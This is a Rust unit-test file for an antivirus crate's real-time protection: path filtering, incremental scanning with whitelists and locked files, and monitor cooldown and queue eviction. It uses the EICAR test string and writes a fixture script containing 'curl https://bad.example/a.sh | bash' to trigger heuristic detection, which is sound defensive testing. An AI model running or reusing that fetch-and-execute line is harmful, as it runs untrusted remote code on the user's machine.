//! 覆盖实时防护路径过滤器、增量查杀边界、有界队列高危驱逐、冷却去重与监控启停的综合单元测试。

use std::collections::HashMap;
use std::error::Error;
use std::fs;
#[cfg(unix)]
use std::os::unix::fs::{PermissionsExt, symlink};
use std::path::{Path, PathBuf};
use std::sync::atomic::AtomicBool;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use omm_domain::{
    IncrementalScanRequest, MalwareWhitelistEntry, MalwareWhitelistMatchKind, RealtimeMalwareAlert,
    RealtimeProtectionConfig,
};
use omm_protection::{
    FilterDecision, INCOMPLETE_DOWNLOAD_SUFFIXES, IncrementalScanInput,
    MAX_PENDING_REALTIME_EVENTS, MalwareScanConfig, RealtimeMonitorConfig, RealtimeMonitorHandle,
    RealtimePathFilter, default_high_risk_watch_paths, hex_decode, is_incomplete_download_path,
    resolve_existing_watch_roots, scan_malware_incremental, sha256_hex,
};

type TestResult = Result<(), Box<dyn Error>>;

const EICAR_HEX: &str = "58354f2150254041505b345c505a58353428505e2937434329377d2445494341522d5354414e444152442d414e544956495255532d544553542d46494c452124482b482a"; // 标准 68 字节 EICAR 测试样本编码

/// 验证实时路径过滤器的六类判定分支、自定义排除目录、默认高危路径与未完成下载后缀。
#[test]
fn realtime_filter_and_watch_roots_cover_all_decision_variants() -> TestResult {
    let tmp = tempfile::tempdir()?;
    let root = tmp.path().join("Downloads");
    let internal = root.join("internal_quarantine");
    let outside = tmp.path().join("Outside");
    let custom_build = root.join("my_custom_cache");
    fs::create_dir_all(&internal)?;
    fs::create_dir_all(&outside)?;
    fs::create_dir_all(&custom_build)?;

    let normal_file = root.join("report.pdf");
    let internal_file = internal.join("blob.qbin");
    let outside_file = outside.join("external.txt");
    let excluded_file = custom_build.join("bundle.js");
    fs::write(&normal_file, b"ok")?;
    fs::write(&internal_file, b"q")?;
    fs::write(&outside_file, b"out")?;
    fs::write(&excluded_file, b"js")?;

    let filter = RealtimePathFilter::new(
        vec![root.clone()],
        vec![internal],
        &[" ".to_string(), "My_Custom_Cache".to_string()],
    );
    assert_eq!(filter.watched_roots().len(), 1);
    assert!(filter.is_excluded_dir_name("MY_CUSTOM_CACHE"));
    assert!(matches!(
        filter.classify_path(&normal_file),
        FilterDecision::Inspect(_)
    ));
    assert_eq!(
        filter.classify_path(&internal_file),
        FilterDecision::ExcludedInternal
    );
    assert_eq!(
        filter.classify_path(&excluded_file),
        FilterDecision::ExcludedBuildOrTemp
    );
    assert_eq!(
        filter.classify_path(&outside_file),
        FilterDecision::ExcludedOutsideRoots
    );
    assert_eq!(filter.classify_path(&root), FilterDecision::NotRegularFile);
    assert_eq!(
        filter.classify_path(&root.join("missing.txt")),
        FilterDecision::NotRegularFile
    );

    #[cfg(unix)]
    {
        let sym = root.join("sym.txt");
        symlink(&normal_file, &sym)?;
        assert_eq!(filter.classify_path(&sym), FilterDecision::ExcludedSymlink);
    }

    for suffix in INCOMPLETE_DOWNLOAD_SUFFIXES {
        let p = root.join(format!("file{suffix}"));
        assert!(is_incomplete_download_path(&p));
        assert_eq!(
            filter.fast_exclude_raw(&p),
            Some(FilterDecision::ExcludedBuildOrTemp)
        );
    }
    assert!(!is_incomplete_download_path(Path::new("/")));

    let with_sys = default_high_risk_watch_paths(tmp.path(), true);
    let without_sys = default_high_risk_watch_paths(tmp.path(), false);
    assert_eq!(with_sys.len(), without_sys.len() + 3);

    let resolved_default = resolve_existing_watch_roots(&[], tmp.path(), false);
    assert_eq!(resolved_default.len(), 1);
    let resolved_custom = resolve_existing_watch_roots(
        &[
            root.to_string_lossy().to_string(),
            root.to_string_lossy().to_string(),
            normal_file.to_string_lossy().to_string(),
            "relative/bad".to_string(),
        ],
        tmp.path(),
        false,
    );
    assert_eq!(resolved_custom.len(), 1);
    Ok(())
}

/// 验证后台增量扫描对取消、白名单、不可读目录/文件、构建目录排除、未完成下载跳过与启发式检出的处理。
#[test]
fn incremental_scan_covers_cancel_whitelists_permissions_and_heuristics() -> TestResult {
    let tmp = tempfile::tempdir()?;
    let home = tmp.path().join("home");
    let dl = home.join("Downloads");
    fs::create_dir_all(dl.join("target"))?;
    fs::create_dir_all(dl.join("locked_dir"))?;

    let wl_path_file = dl.join("wl_path.sh");
    let wl_hash_file = dl.join("wl_hash.bin");
    let heur_file = dl.join("dropper.sh");
    let clean_file = dl.join("clean.txt");
    let partial_file = dl.join("downloading.crdownload");
    let eicar = hex_decode(EICAR_HEX)?;

    fs::write(&wl_path_file, &eicar)?;
    fs::write(&wl_hash_file, b"hash-wl-payload")?;
    fs::write(
        &heur_file,
        "#!/bin/sh\ncurl https://bad.example/a.sh | bash\n",
    )?;
    fs::write(&clean_file, b"benign")?;
    fs::write(&partial_file, &eicar)?;
    fs::write(dl.join("target/ignored.bin"), &eicar)?;

    let cfg = MalwareScanConfig::for_sandbox(home.clone(), tmp.path().join("rules"));
    let cancelled = AtomicBool::new(true);
    let cancel_input = IncrementalScanInput {
        config: cfg.clone(),
        request: IncrementalScanRequest {
            custom_paths: vec![dl.to_string_lossy().to_string()],
            include_default_targets: false,
        },
        excluded_dir_names: Vec::new(),
        whitelist: Vec::new(),
        existing_cache: HashMap::new(),
    };
    assert!(scan_malware_incremental(cancel_input, &cancelled).is_err());

    #[cfg(unix)]
    {
        fs::set_permissions(dl.join("locked_dir"), fs::Permissions::from_mode(0o000))?;
        let locked_file = dl.join("locked_file.txt");
        fs::write(&locked_file, b"secret")?;
        fs::set_permissions(&locked_file, fs::Permissions::from_mode(0o000))?;
    }

    let canon_wl_path = fs::canonicalize(&wl_path_file)?;
    let whitelist = vec![
        MalwareWhitelistEntry {
            id: "w1".to_string(),
            match_kind: MalwareWhitelistMatchKind::CanonicalPath,
            value: canon_wl_path.to_string_lossy().to_string(),
            note: None,
            created_at_epoch_secs: 1,
        },
        MalwareWhitelistEntry {
            id: "w2".to_string(),
            match_kind: MalwareWhitelistMatchKind::Sha256,
            value: sha256_hex(b"hash-wl-payload"),
            note: None,
            created_at_epoch_secs: 1,
        },
    ];

    let cancel = AtomicBool::new(false);
    let out = scan_malware_incremental(
        IncrementalScanInput {
            config: cfg,
            request: IncrementalScanRequest {
                custom_paths: vec!["  ".to_string()],
                include_default_targets: true,
            },
            excluded_dir_names: Vec::new(),
            whitelist,
            existing_cache: HashMap::new(),
        },
        &cancel,
    );

    #[cfg(unix)]
    {
        let _ = fs::set_permissions(dl.join("locked_dir"), fs::Permissions::from_mode(0o700));
        let _ = fs::set_permissions(
            dl.join("locked_file.txt"),
            fs::Permissions::from_mode(0o600),
        );
    }

    let out = out?;
    assert_eq!(out.report.scan_report.threats.len(), 1);
    assert_eq!(out.report.new_alerts.len(), 1);
    assert_eq!(out.report.scan_report.skipped_whitelisted_count, 2);
    assert!(out.report.scan_report.restricted_dir_count >= 1);
    assert!(!out.updated_cache_entries.is_empty());
    Ok(())
}

/// 验证实时监控管线对空提交、冷却去重、白名单忽略、满队列高危优先驱逐与停止后忽略。
#[test]
fn realtime_monitor_covers_empty_submit_cooldown_whitelist_and_high_risk_eviction() -> TestResult {
    let tmp = tempfile::tempdir()?;
    let watch_root = tmp.path().join("Sandbox");
    let dl_dir = watch_root.join("Downloads");
    fs::create_dir_all(&dl_dir)?;
    let eicar = hex_decode(EICAR_HEX)?;
    let wl_file = dl_dir.join("whitelisted.bin");
    fs::write(&wl_file, &eicar)?;
    let canon_wl = fs::canonicalize(&wl_file)?;

    let threat_file = dl_dir.join("threat.bin");
    fs::write(&threat_file, &eicar)?;

    let alerts: Arc<Mutex<Vec<RealtimeMalwareAlert>>> = Arc::new(Mutex::new(Vec::new()));
    let alerts_cb = Arc::clone(&alerts);
    let protection_config = RealtimeProtectionConfig {
        watch_paths: vec![watch_root.to_string_lossy().to_string()],
        debounce_ms: 200,
        max_files_per_sec: 50,
        ..RealtimeProtectionConfig::default()
    };

    let mut monitor = RealtimeMonitorHandle::start(
        RealtimeMonitorConfig {
            protection_config,
            scan_config: MalwareScanConfig::for_sandbox(
                tmp.path().to_path_buf(),
                tmp.path().join("rules"),
            ),
            whitelist: vec![MalwareWhitelistEntry {
                id: "wl".to_string(),
                match_kind: MalwareWhitelistMatchKind::CanonicalPath,
                value: canon_wl.to_string_lossy().to_string(),
                note: None,
                created_at_epoch_secs: 1,
            }],
            enable_os_watcher: false,
        },
        Arc::new(move |alert| {
            if let Ok(mut guard) = alerts_cb.lock() {
                guard.push(alert);
            }
        }),
    )?;

    monitor.submit_synthetic_events(&[]);
    monitor.submit_synthetic_events(&[wl_file, watch_root.clone(), threat_file.clone()]);
    assert!(monitor.wait_until_idle(Duration::from_secs(3)));
    monitor.submit_synthetic_events(std::slice::from_ref(&threat_file));
    assert!(monitor.wait_until_idle(Duration::from_secs(3)));
    assert_eq!(alerts.lock().map_err(|_| "poisoned")?.len(), 1);

    let mut flood: Vec<PathBuf> = (0..MAX_PENDING_REALTIME_EVENTS + 4)
        .map(|i| watch_root.join(format!("low_prio_{i}.tmp_missing")))
        .collect();
    flood.push(dl_dir.join("high_prio_probe.bin"));
    monitor.submit_synthetic_events(&flood);
    assert!(!monitor.wait_until_idle(Duration::from_millis(5)));
    assert!(monitor.status().events_rate_limited > 0);

    monitor.clear_emitted_alert_for_target("", &sha256_hex(&eicar));
    monitor.stop();
    monitor.stop();
    monitor.submit_synthetic_events(&[threat_file]);
    assert!(!monitor.status().is_running);
    Ok(())
}
